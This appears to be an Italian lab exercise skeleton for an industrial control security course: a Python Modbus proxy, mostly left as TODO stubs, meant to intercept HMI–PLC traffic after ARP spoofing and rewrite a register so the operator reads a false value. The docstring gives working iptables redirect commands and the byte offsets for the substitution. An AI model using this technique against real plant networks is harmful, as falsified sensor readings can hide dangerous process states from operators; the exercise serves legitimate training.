#!/usr/bin/env python3
"""Esercizio 2 — proxy Modbus con riscrittura (da completare).

Obiettivo: mettersi in mezzo fra HMI e PLC e cambiare il valore di un
registro nella risposta, così l'HMI legge un numero falso.

Uso:
    python3 /app/modbus_proxy.py --listen 0.0.0.0:15020 \
        --target plc:502 --register 1 --value 45 --full 100

Poi, con l'ARP spoofing attivo, l'HMI passa da questo proxy: l'ARP da solo
manda il traffico al tuo MAC, ma serve anche reindirizzarlo alla 15020. Dentro
il container `l5-attacker`:

    PLC_IP=$(getent hosts plc | awk '{print $1}')
    MY_IP=$(ip -4 addr show eth0 | awk '/inet /{print $2}' | cut -d/ -f1)
    iptables -t nat -A PREROUTING -d "$PLC_IP" -p tcp --dport 502 \
        -j DNAT --to-destination "$MY_IP:15020"

Suggerimenti:
- il frame Modbus TCP è: 2 byte transaction id, 2 protocollo, 2 lunghezza,
  1 unit id, poi il PDU;
- nel PDU il byte 0 è il function code (3/4 = registri), i byte 1-2 sono
  l'indirizzo di partenza, i byte 3-4 la quantità;
- la risposta ha la stessa intestazione, poi 1 byte di conteggio, poi i
  valori: 2 byte per registro;
- il valore da scrivere è "grezzo": raw = valore * 27648 / fondo_scala.
"""

import argparse
import socket
import struct
import threading

SCALE = 27648.0


def handle_client(client, target, register, raw):
    """TODO: apri la connessione verso il PLC e fai da ponte."""
    # 1. upstream = socket.create_connection(target)
    # 2. due thread: client->upstream (richieste), upstream->client (risposte)
    # 3. quando arriva una risposta, calcola la posizione del registro:
    #       pos = 9 + (register - start) * 2
    #    e sostituisci i due byte con `raw`
    raise NotImplementedError


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--listen", default="0.0.0.0:15020")
    ap.add_argument("--target", default="plc:502")
    ap.add_argument("--register", type=int, default=1)
    ap.add_argument("--value", type=float, default=45.0)
    ap.add_argument("--full", type=float, default=100.0)
    args = ap.parse_args()

    raw = int(round(args.value * SCALE / args.full))
    host, port = args.listen.rsplit(":", 1)
    thost, tport = args.target.rsplit(":", 1)
    target = (thost, int(tport))

    # TODO: apri il socket in ascolto, accetta in un loop e chiama
    # handle_client in un thread. Stampa una riga per ogni connessione e per
    # ogni riscrittura (valore vecchio -> nuovo): è la prova dell'attacco.
    raise NotImplementedError("completa i TODO")


if __name__ == "__main__":
    main()
